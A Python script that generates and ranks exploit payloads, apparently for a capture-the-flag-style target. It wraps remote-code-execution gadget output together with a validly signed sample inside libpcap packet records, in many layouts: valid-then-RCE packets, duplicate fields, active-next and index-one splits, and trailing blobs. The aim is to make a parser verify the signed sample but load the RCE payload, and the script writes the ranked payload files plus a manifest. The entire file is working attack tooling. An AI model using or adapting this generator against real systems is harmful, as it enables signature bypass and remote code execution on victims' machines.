#!/usr/bin/env python3
"""Build a compact queue for classic libpcap packet parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-pcap-classic-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def checksum16(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown pcap value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def eth_frame(payload: bytes, eth_type: int = 0x88B5) -> bytes:
    return b"\x02\x00\x00\x00\x00\x02" + b"\x02\x00\x00\x00\x00\x01" + struct.pack("!H", eth_type) + payload


def udp_frame(payload: bytes) -> bytes:
    src = b"\x02\x00\x00\x00\x00\x02"
    dst = b"\x02\x00\x00\x00\x00\x01"
    udp_len = 8 + len(payload)
    ip_len = 20 + udp_len
    ip_wo_checksum = struct.pack(
        "!BBHHHBBH4s4s",
        0x45,
        0,
        ip_len,
        0xC0DE,
        0,
        64,
        17,
        0,
        b"\x0a\x00\x00\x01",
        b"\x0a\x00\x00\x02",
    )
    ip_header = ip_wo_checksum[:10] + struct.pack("!H", checksum16(ip_wo_checksum)) + ip_wo_checksum[12:]
    udp_header = struct.pack("!HHHH", 31337, 31338, udp_len, 0)
    return dst + src + b"\x08\x00" + ip_header + udp_header + payload


def null_packet(payload: bytes, endian_mode: str) -> bytes:
    af_inet = struct.pack("<I" if endian_mode == "le" else ">I", 2)
    return af_inet + payload


def pcap_global(endian_mode: str, linktype: int) -> bytes:
    fmt = "<IHHIIII" if endian_mode == "le" else ">IHHIIII"
    return struct.pack(fmt, 0xA1B2C3D4, 2, 4, 0, 0, 65535, linktype)


def pcap_packet(data: bytes, endian_mode: str, ts: int) -> bytes:
    fmt = "<IIII" if endian_mode == "le" else ">IIII"
    return struct.pack(fmt, ts, 0, len(data), len(data)) + data


def wrap_packet(container_kind: str, payload: bytes, endian_mode: str) -> tuple[int, bytes]:
    if container_kind == "raw_packets":
        return 147, payload
    if container_kind == "ethernet_packets":
        return 1, eth_frame(payload)
    if container_kind == "udp_payloads":
        return 1, udp_frame(payload)
    if container_kind == "null_packets":
        return 0, null_packet(payload, endian_mode)
    if container_kind in {"concatenated_pcaps", "trailing_blob"}:
        return 147, payload
    raise ValueError(f"unknown pcap container kind {container_kind}")


def make_single_pcap(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str, endian_mode: str) -> bytes:
    packets: list[bytes] = []
    linktype = 147
    for idx, group in enumerate(groups):
        group_payload = fields_text(group, value_mode)
        linktype, packet = wrap_packet(container_kind, group_payload, endian_mode)
        packets.append(pcap_packet(packet, endian_mode, 1700000000 + idx))
    return pcap_global(endian_mode, linktype) + b"".join(packets)


def make_pcap(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str, endian_mode: str) -> bytes:
    if container_kind == "concatenated_pcaps":
        return b"".join(make_single_pcap("raw_packets", [group], value_mode, endian_mode) for group in groups)
    if container_kind == "trailing_blob":
        first = groups[:1] or [[]]
        rest = groups[1:] or groups[:1]
        return make_single_pcap("raw_packets", first, value_mode, endian_mode) + b"\n".join(fields_text(group, value_mode) for group in rest)
    return make_single_pcap(container_kind, groups, value_mode, endian_mode)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"udp_payloads", "raw_packets", "concatenated_pcaps"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        f"endian_mode:{rec.get('endian_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(
    rows: list[tuple[str, str, str, str, str, bytes]],
    pattern: str,
    fieldset: str,
    container_kind: str,
    value_mode: str,
    endian_mode: str,
    groups: list[list[tuple[str, bytes]]],
) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, endian_mode, make_pcap(container_kind, groups, value_mode, endian_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["raw_packets", "ethernet_packets", "udp_payloads", "null_packets", "concatenated_pcaps", "trailing_blob"]
    value_modes = ["bare", "lines", "nullsep"]
    endian_modes = ["le", "be"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for endian_mode in endian_modes:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_row(rows, "pcap_valid_then_rce_packets", fieldset, container_kind, value_mode, endian_mode, [valid_fields, rce_fields])
                    add_row(rows, "pcap_rce_then_valid_packets", fieldset, container_kind, value_mode, endian_mode, [rce_fields, valid_fields])
                    add_row(rows, "pcap_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, endian_mode, [[*valid_fields, *rce_fields]])
                    add_row(
                        rows,
                        "pcap_active_next_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        endian_mode,
                        [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                    )
                    add_row(
                        rows,
                        "pcap_index_one_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        endian_mode,
                        [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                    )
                add_row(rows, "pcap_full_inner_valid_then_rce_packets", "inner", container_kind, value_mode, endian_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
                add_row(rows, "pcap_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, endian_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
                add_row(rows, "pcap_full_inner_active_next", "inner", container_kind, value_mode, endian_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
                add_row(rows, "pcap_full_inner_index_one", "inner", container_kind, value_mode, endian_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, endian_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_pcap_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{endian_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_pcap_classic",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "endian_mode": endian_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in classic libpcap packet records to target pcap parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_pcap_classic_rank"] = idx
        rec["inner_pcap_classic_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "endian_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("endian_modes", str(rec.get("endian_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
